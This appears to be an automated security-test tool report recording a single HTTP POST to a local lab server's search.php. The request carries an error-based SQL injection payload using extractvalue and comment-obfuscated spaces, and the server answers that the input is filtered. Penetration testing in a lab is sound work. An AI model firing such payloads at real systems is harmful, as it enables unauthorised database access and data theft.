# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-3
- **Identifier**: sqli_error_based_extractvalue
- **Call ID**: 3EcMV69Zb2byi5IQjleHMehLZns

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username='/**/AND/**/extractvalue(1,concat(0x7e,version()))--/**/
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (357 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 107
Content-Type: application/x-www-form-urlencoded

username=%27%2F%2A%2A%2FAND%2F%2A%2A%2Fextractvalue%281%2Cconcat%280x7e%2Cversion%28%29%29%29--%2F%2A%2A%2F
[info] remote 127.0.0.1:8080 is open
[info] dns: 176ns, connect: 308.831µs, server: 4.746899ms, total: 5.426896ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:357] saved to /home/djx/yakit-projects/temp/http-request-228258333.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-861189657.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:57:04 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
